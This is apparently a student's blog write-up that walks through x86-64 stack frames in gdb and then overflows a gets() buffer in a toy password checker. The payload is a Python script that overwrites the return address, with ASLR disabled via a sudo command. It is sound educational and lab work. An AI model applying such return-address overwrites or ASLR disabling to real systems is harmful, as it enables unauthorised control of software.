---
title: "Learning about buffer overflows"
date: 2026-12-06
summary: "Understanding more about how the stack works during function calls and managing to overwrite the return value to hijack the program flow."
---

In the Lecture "IT-Sicherheit" (IT-Security) at the University of Bonn, a section is dedicated to buffer overflow attacks in theory: What they are, how they work.
All is done under a lot of assumptions regarding memory layout and security features being disabled.
The attacks aren't performed practically, so I wanted to try that out.

The goal was the follwoing: Given a simple program that checks if a string read through `stdin` matches a hard-coded password, try to provide a payload that leads to the program jumping into the function that should normally only be called if the password was valid.

## Verifying theory: function calls

First, I wanted to verify the assumptions I had from lecture.
Those are the following:
- When a program calls a function, multiple fings happen:
    - First, the address of the statement after the `call` statement is saved to the stack such that the program can continue to execute at the right place.
    - Second, the current value of `rbp` (the frame pointer) is saved to the stack in order to restore the previous' function stack frame.
    - Third, the `rbp` value is set to that of `rsp` (the stack pointer) to set the starting address of the new stack frame.
    - Fourth, `rsp` is decremented by the amount of bytes needed to store the variables declared in the functions body.
- When exeting a function another series of steps occur:
    - First, `rsp` is set to `rbp` to restore the stack pointer based on the previous' function stackframe.
    - Then, the previous valud of `rbp` is restored by popping the current top-of-stack value into `rbp`.
    - Last, the return address is popped into the instruction pointer `rip` such that the program will continue execution after the line of code that called the function.

### Stackframes

The following are my expectations on how programs behave.
During execution, every function has it's own so called "stackframe".
Inside that stackframe, variables local to that function are stored.

These stackframes live -- surprise! -- one the stack.
With memory addresses growing upwards, the stack grows downwards: From high memory addresses to low ones.
This means, that the top-most element of the stack (top-of-stack) is actually at the lowest address out of all stack elements.

This means that for every function being called, a block of memory is reserved below the previously bottom-most chunk.
Somehow, the program has to keep track inside which stackframe it is.
This is done through the two registers `rsp` (stackpointer) and `rbp` (basepointer or framepointer).

`rsp` points to the top-of-stack (lowest address of the stack).
`rbp` points to the starting point of the currently active stackframe (somewhere above `rsp`).
Between the two, live the local variables of a function.

Take the following -- slightly useless -- program:

```C
void h() {
    char c = 'J';
}

void g() {
    h();
}

void f() {
    int a = 4;
    int b = 2;
}

int main() {
    int n = 0;
    f();
    g();
}
```

When it gets executed, first, a stackframe is created for the `main` function.
When `f` gets called, a new stackframe is created for the function (meaning `rbp` is pushed onto the stack, then set to the value of `rsp` and `rsp` is decremented to make space for the variables `a` and `b`).

When the program returns from `f`, the previous stackframe of the `main` function is restored by reverting the changes done to `rsp` and `rbp`.
Calling `g` leads to a stackframe being created for that function.
The stackframe is located where the previous stackframe of `f` was.

Because `h` is called inside `g`, another stackframe is placed below the one for the function `g`.
At that moment, there are three stackframes present and `rbp` and `rsp` are encapsulating the stackframe for the `h` function.
When returning from `h` and `g` the registers `rsp` and `rbp` are restored to the values 

<div class="highlight-block highlight-note">
An interesting note: the values stored on the stack are still present.
They don't get zeroed-out or something.
Meaning, the next function could actually read out the values of the previous one.
</div>


### Calling a function

I wanted to check how close to reality this was.
So, the goal was to manually step through the compiled program using `gdb` and watch the stack.

This is the program I used:
```C
#include <stdio.h>
#include <string.h>

int do_something() {
  int k = 5;
  int n = 0x10203040;
  n = n + k;
}

int main() {
  int n = 100;
  char c = 'A';
  do_something();
}
```

The program was compiled with the `-g` flag to get debugging information.
That way, `gdb` can be used properly:
```bash
$ gcc -g -o program-flow program-flow.c
```

In `gdb`, the command `disassemble <function>` can be used to show the assembly instructions that make up the function.
Adding `/s` before the function shows which assembly instructions make up which C-instructions.
Disassembling `main`:
```C
(gdb) disassemble /s main
Dump of assembler code for function main:
program-flow.c:
11      int main() {
   0x0000555555555144 <+0>:     push   rbp
   0x0000555555555145 <+1>:     mov    rbp,rsp
   0x0000555555555148 <+4>:     sub    rsp,0x10

12        int n = 100;
   0x000055555555514c <+8>:     mov    DWORD PTR [rbp-0x4],0x64

13        char c = 'A';
   0x0000555555555153 <+15>:    mov    BYTE PTR [rbp-0x5],0x41

14      
15        do_something();
=> 0x0000555555555157 <+19>:    call   0x555555555129 <do_something>
   0x000055555555515c <+24>:    mov    eax,0x0

16      }
   0x0000555555555161 <+29>:    leave
   0x0000555555555162 <+30>:    ret
End of assembler dump.
```

The first three assembly instructions match my expectations.
pushing `rbp` to the stack, setting `rbp` to the value of `rsp` and decrementing `rsp` to make space for local variables:
```asm
0x0000555555555144 <+0>:     push   rbp
0x0000555555555145 <+1>:     mov    rbp,rsp
0x0000555555555148 <+4>:     sub    rsp,0x10
```

Given that `main` has the local variables `n` (integer, 4 Bytes) and `c` (character, 1 Byte) I didn't really know why `rsp` was decremented by `0x10` (16).

A breakpoint is set at the beginning of the main function using `b main`.
Then, the `gdb` command `n` ist used to execute the current command and go to the next instruction until reaching the `call` statement.

Before executing it, the stack and a few interesting registers are inspected.
In `gdb` you can print the value of a register using the command `p $<register>` (e.g. `p $rbp`, to view the basepointer).
You can view memory using the command `x/<number-of-units><unit><output-format> $<register>` (e.g. `x/8bx $rsp` shows `8` bytes (`b`) in hexadecimal (`x`) format, starting at the address the stackpointer `rsp` points to).

---

#### Pushing `rip` onto the stack

At this point in the execution, the three most interesting registers are `rip` (instruction pointer), `rbp` and `rsp`:
```asm
(gdb) p $rip
$8 = (void (*)()) 0x555555555157 <main+19>

(gdb) p $rbp
$9 = (void *) 0x7fffffffda50

(gdb) p $rsp
$10 = (void *) 0x7fffffffda40
```

Viewing the stack starting 8 bytes befor the current `rsp` value shows the following:
```asm {hl_lines=[2]}
(gdb) x/24bx $rsp-8
0x7fffffffda38: 0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
0x7fffffffda40: 0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
0x7fffffffda48: 0x00    0x00    0x00    0x41    0x64    0x00    0x00    0x00
```

As the next command that will be executed is a `call` command, the address of the next command should be pushed onto the stack (meaning `rsp` get's decremented by 8 bytes, as this is a 64-bit system, and then the address get's written).
The next instruction after the `call` statement is
```asm
0x000055555555515c <+24>:    mov    eax,0x0
```
. This means, as the current value of `rsp` is `0x7fffffffda40`, the 8 bytes `0x000055555555515c` should be written at the address `0x7fffffffda38` (the line highlighted above).
Luckily, this is actually what happened:
```asm {hl_lines=[2]}
(gdb) x/24bx $rsp
0x7fffffffda38: 0x5c    0x51    0x55    0x55    0x55    0x55    0x00    0x00
0x7fffffffda40: 0x00    0x00    0x00    0x00    0x00    0x00    0x00    0x00
0x7fffffffda48: 0x00    0x00    0x00    0x41    0x64    0x00    0x00    0x00
```

The bytes are in reverse ordering because of little endian.
Viewing the same bytes as giant words, not bytes, shows it more clearly:
```asm
(gdb) x/4gx $rsp-8
0x7fffffffda30: 0x0000000000000000      0x000055555555515c
0x7fffffffda40: 0x0000000000000000      0x0000006441000000
```
#### Pushing `rbp` onto the stack

Looking at the disassembled `do_something` function shows this:
```asm
(gdb) disassemble /s do_something 
Dump of assembler code for function do_something:
program-flow.c:
4       int do_something() {
   0x0000555555555129 <+0>:     push   rbp
   0x000055555555512a <+1>:     mov    rbp,rsp

5         int k = 5;
   0x000055555555512d <+4>:     mov    DWORD PTR [rbp-0x4],0x5

6         int n = 0x10203040;
   0x0000555555555134 <+11>:    mov    DWORD PTR [rbp-0x8],0x10203040

7         n = n + k;
   0x000055555555513b <+18>:    mov    eax,DWORD PTR [rbp-0x4]
   0x000055555555513e <+21>:    add    DWORD PTR [rbp-0x8],eax

8       }
   0x0000555555555141 <+24>:    nop
   0x0000555555555142 <+25>:    pop    rbp
   0x0000555555555143 <+26>:    ret
End of assembler dump.
```

First, let's view the stack again, before performing the `push` command:
```asm
(gdb) x/4gx $rsp-8
0x7fffffffda30: 0x0000000000000000      0x000055555555515c
0x7fffffffda40: 0x0000000000000000      0x0000006441000000
```

Again, `rbp` is 8 bytes large, so theoretically, `rsp` should be decremented by 8 and then the current value of `rbp` written to the stack.
The location would be the first 8 bytes of zeroes in the above output.

Current `rbp` value:
```asm
(gdb) p $rbp
$20 = (void *) 0x7fffffffda50
```

After running the instruction `push rbp`, this is what the stack looks like:
```asm
(gdb) x/4gx $rsp
0x7fffffffda30: 0x00007fffffffda50      0x000055555555515c
0x7fffffffda40: 0x0000000000000000      0x0000006441000000
```

#### Setting `rbp` to `rsp`

This wasn't really that interesting.
Here are the values before the instruction:
```asm
(gdb) p $rbp
$23 = (void *) 0x7fffffffda50

(gdb) p $rsp
$22 = (void *) 0x7fffffffda30
```
And after running `mov rbp, rsp`:
```asm
(gdb) p $rbp
$25 = (void *) 0x7fffffffda30
```

#### Decrementing `rsp` to make space for local variables

This was where the first discrepency between reality and lecture appeared.
In the `main` function, the `rsp` value was decremented by `0x10`:
```asm
11      int main() {
   0x0000555555555144 <+0>:     push   rbp
   0x0000555555555145 <+1>:     mov    rbp,rsp
   0x0000555555555148 <+4>:     sub    rsp,0x10

12        int n = 100;
   0x000055555555514c <+8>:     mov    DWORD PTR [rbp-0x4],0x64
```
This did not happen in `do_something`:
```asm
4       int do_something() {
   0x0000555555555129 <+0>:     push   rbp
   0x000055555555512a <+1>:     mov    rbp,rsp

5         int k = 5;
   0x000055555555512d <+4>:     mov    DWORD PTR [rbp-0x4],0x5

```

Why?
I didn't know.
Doing a bit of research lead me to what is known as the "red zone".
Apparently there's an optimization regarding the `rsp` pointer:
"The 128 bytes below RSP are the red zone. Signal and interrupt handlers must not change them, so a function may keep data there that it does not need across a call, without moving RSP. A leaf function can keep its whole frame there." ([x86-64.net#the-red-zone](https://x86-64.net/abi/sysv-x86-64/#the-red-zone))

A leaf function is just a function that doesn't have any function calls inside it.
Through this mechanism, the decrementing of `rsp` at the beginning of a the execution of a leaf function and the incrementing of `rsp` at the end of the function is performed and 2 instructions saved.

You can test this out yourself.
Take the above program, but add another function call inside `do_something` and when you look at the assembly, you'll see that `rsp` get's decremented this time.

### Returning from a function

Because of the above mentioned "red zone", the usually first step of setting `rsp` to `rbp` won't happen here.

#### Restoring `rbp`

This means, the first thing that will happen is restoring the previous `rbp` value by popping it from the stack.

Here are the current `rsp` and `rbp` values (identical because of "red zone"):
```asm
(gdb) p $rbp
$31 = (void *) 0x7fffffffda30

(gdb) p $rsp
$35 = (void *) 0x7fffffffda30
```

This is the state of the stack:
```asm
(gdb) x/6gx $rsp-16
0x7fffffffda20: 0x0000000000000000      0x0000000510203045
0x7fffffffda30: 0x00007fffffffda50      0x000055555555515c
0x7fffffffda40: 0x0000000000000000      0x0000006441000000
```

As you can see, right now, the `rsp` value points to the value `0x00007fffffffda50`.
Which means, that value should be written into `rsp` when executing the next instruction.

Here are the new register values after running the `pop rbp` command:
```asm
(gdb) p $rsp
$36 = (void *) 0x7fffffffda38

(gdb) p $rbp
$37 = (void *) 0x7fffffffda50
```
Both changed because, as `rsp` got incremented by 8 because of the `pop` operation and `rbp` changed because the value that got popped got written into it.

#### Restoring `rip`

In the state of the stack from above, `rsp` points to the value in the right column and second row: `0x000055555555515c`.
To recall, this is the value of the instuction after the call statement in the `main` function:
```asm {hl_lines=[3]}
15        do_something();
   0x0000555555555157 <+19>:    call   0x555555555129 <do_something>
   0x000055555555515c <+24>:    mov    eax,0x0
```
The current value of the instruction poitner `rip` is:
```asm
(gdb) p $rip
$39 = (void (*)()) 0x555555555143 <do_something+26>
```

This is the `ret` statement in the `do_something` function:
```asm
   0x0000555555555143 <+26>:    ret
```

After executing the instruction, here is the new value of `rip`:
```asm
(gdb) p $rip
$40 = (void (*)()) 0x55555555515c <main+24>
```
All as expected.

### Learnings

The stack pointer only get's decremented in non-leaf functions for optimization.

One thing remained unclear: Why did `rsp` get decremented by `0x10` in `main` when the local variables only amount to 5 bytes?
After looking into it, the result is, that the stack pointer `rsp` always get's decremented by multiples of 16.
Meaning, up to and including 16 bytes of local variables, `rsp` gets decremented by `0x10`, when adding another char to the variables, it get's decremented by `0x20` (32).

## Concept behind buffer overflows

With a clearer understanding of how the stack and respective registers work next comes the theory behind the attack.

The idea is this: There are certin functions in C that copy data from one location to another or read input from `stdin` into a variable.
The target location is specified through an address.
Some of these functions do not verify if the given data is at most as many bytes large as the variable the address is pointing to is.

If the given data is less than or equal to the size of the variable, all is fine.
If the given data is greater than the variable, issues occur because the data that get's written will just overwrite what ever is at the location in memory.

As I'm focusing on the stack, the things that can be overwritten are the everything that resides on the stack: other variables, but also control data such as the values of `rbp` pushed to the stack or the return address that will be popped into `rip` when returning from a function.

### Stack layout

There is a structure to how variabels are located in the stack.
Every variable that is defined inside a function is placed in decreasing memory address location.
Take the following function:
```C
void some_function() {
    int number = 0x10203040;
    int ints[4] = {1, 2, 3, 4};
    char c = 'J';

    printf("Because of this line, it's not a leaf function\n");
}
```
When this function is called, a stackframe is created (meaning `rbp` and `rsp` are manipulated).
As the `number` is first in the code, it's placed at the highest address of the three variables: `rbp-4`.
After that comes an integer array `ints`, which will be placed at `rbp-20`.
The elements of the array are in ascending order, meaning, the element at index `0`, `1`, `2` and `3` are located at `rbp-20`, `rbp-16`, `rbp-12` and `rbp-8` respectively.
And after that comes a character `c` at `rbp-21`.
As these variables take up 21 Bytes, and `some_function` is not a leaf function, `rsp` is decremented by 32.

**TODO: stackframe image**

### The attack in theory

With that in mind, the idea of the attack is quite simple.
When calling a function that doesn't verify it's input length, every value on the stack that comes before the given address can be overwritten.

To test that out, I used the following program:
```C
#include <stdio.h>
#include <string.h>
#include <unistd.h>

int check_password() {
    char input[0x10];

    printf("\nEnter password: ");
    gets(input);

    return !strcmp(input, "thepassword");
}

void granted() {
    printf("Welcome!\n");
}

int main() {
    if (check_password()) {
        granted();
    }
}
```

The function `check_password` only contains a character array of size 16 and no other variables.
The goal is to overwrite the value that will be popped into `rip` when reaching the return statement such that the program will continue at `granted` even though a invalid password was entered.

So, what does the payload look like?

`input` is of size 16.
When entering text into `stdin`, the function `gets` reads until it finds a Null-Terminaotr (`\0`) or an `EOF`.
The value that get's written into `input` also contains the `\0` at the end, so, as long as the input contains at most 15 characters, everything behaves as it's supposed to.

When calling `check_password`, first, the address of the next instruction get's pushed onto the stack, which are 8 Bytes.
After that, the current value of `rbp` is pushed, which are another 8 Bytes.

So, in order to get to the first Byte of the value that will be popped into `rip`, I have to enter 16 Bytes to get to the `rbp` value and then another 8 Bytes to get to the target address.
There, I'd have to enter the address of the `granted` function.
Something like this: `AAAA AAAA AAAA AAAA BBBB BBBB <address-of-granted>` (the spaces are just so that you can read it more easily)

#### Verifying theory

Without knowing yet how to provide the address of `granted`, I wanted to check if the offset was correct.
This is the stack before entering the test-payload:
```asm
(gdb) x/4gx $rsp
0x7fffffffda40: 0x0000000000000000      0x0000000000000000
0x7fffffffda50: 0x00007fffffffda60      0x00005555555551d5
```

At this situation `rbp` has the value `0x00007fffffffda50` and it's previous value was `0x00007fffffffda60`, as you can see by the value at that address.
The address the program normally continues at is `0x00005555555551d5`.

Antering 16 `A`'s (which is `0x41` in ASCII), should overwrite the entire first row of zeros.
Then, 8 `B`'s (`0x42` ASCII) should overwrite the previous `rbp` value.
After that, 8 `C`'s  (`0x43` ASCII) should overwrite the last 8 Bytes.
So the "payload" is `AAAAAAAAAAAAAAAABBBBBBBBCCCCCCCC`.

This is the stack after entering the string:
```asm
(gdb) x/4gx $rsp
0x7fffffffda40: 0x4141414141414141      0x4141414141414141
0x7fffffffda50: 0x4242424242424242      0x4343434343434343
```

So, I now know how many characters to enter to overwrite the target address.

## Performing the attack

### Issues with ASLR

I don't know the address of `granted`.
I created a small C program that just prints the address of the two functions specified in it:
```C
#include <stdio.h>

void other() {
    int n = 0;
    int a = 0;
    int b = 0;
}

int main() {
    printf("address of main: %p\n", main);
    printf("address of other: %p\n", other);
}
```

Compiling this and executing it a few times shows the following:
```bash
./aslr-testing
address of main: 0x5628067eb155
address of other: 0x5628067eb139

./aslr-testing
address of main: 0x5632eb158155
address of other: 0x5632eb158139

./aslr-testing
address of main: 0x562ddcc49155
address of other: 0x562ddcc49139
```

So, the addresses of functions are different from execution to execution.
This is known as Address-Space Layout Randomization (ASLR).
It's purpose is to prevent the thing I'm trying to do here....
Luckily, it can be disabled:
```bash
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

Now, I get constant addresses:
```bash
./aslr-testing
address of main: 0x555555555155
address of other: 0x555555555139

./aslr-testing
address of main: 0x555555555155
address of other: 0x555555555139
```

Don't forget to enable it after you're done:
```bash
echo 2 | sudo tee /proc/sys/kernel/randomize_va_space
```

### How do I provide valid addresses as input?

Earlier, when talking about the theory, I said that the payload is something like `AAAA AAAA AAAA AAAA BBBB <address-of-granted>`.
The issue with this is the following: Every character entered into `stdin` is represented as a single Byte.
This means, I can't jus enter the address of the `granted` function like this: `AAAA AAAA AAAA AAAA BBBB 5555555551b1`, as the last sequence of numbers are 12 characters, so 12 Byte, but addresses are only 8 Byte.

Further more, the encoding of those characters doesn't respond to the actual character.
Meaning, the character `5` is actually `0x35` (ASCII).

Trying to construct the encoding through ASCII characters, leads to `0x55` being `U`, `0x51` being `Q` and `0xb1` doesn't exist because ASCII only goes up to 127.

So, the next question is this: How do I provide a valid address as input via `stdin`?

Addresses are 64 Bit unsigned integers.
So the actual question is: how do I enter a 64-bit unsigned integer?

This can actually be done using Python:
```py
import sys
import struct

address = struct.pack("<Q", 0x5555555551b1)
sys.stdout.buffer.write(address)
```

Here, the "`<`" means, that it is Little-Endian encoding and the "`Q`" means thta it's an unsigned 64-bit integer.
Executing this leads to a weird non-printable character and then the manually identified `Q` and `U`'s
```bash
$ python3 print-address.py
�QUUUU
```

### A working exploit

The current script for printing a valid address needs to me modified in order to print the entire payload.
Basically, just adding 24 Bytes as a prefix to get to the target address:
```py
import sys
import struct

padding = b"A" * 24
address = struct.pack("<Q", 0x5555555551b1)

sys.stdout.buffer.write(padding + address)
```

Then, I need a way of using the generated output and not printing it to the terminal but feeding it as input into the c program.
This can be done using pipes.

First test:
```bash
$ python3 payload_generator.py | ./buffer-overflow-rip

Enter password: Welcome!
zsh: done                python3 payload_generator.py |
zsh: segmentation fault  ./buffer-overflow-rip
```

Looks like it worked!
Though the output is not that nice, as the print statement of `Welcome!` is after the `Enter password:` prompt.
I don't mind.

This does result in `buffer-overflow-rip` failing because of a segmentation fault....
This is the case because we forced it to jump into the `granted` function.
When that function is done, it returns and executes the regular operations of popping the stack value into `rbp` (which now are a bunch invalid bytes).
Then, it would pop the next value into `rip` which results in it jumping to some location it's not supposed to be.

### Getting to a error-free program shutdown

## Can I get a shell from this?

### Making it easier to hit the target: NOP-sled
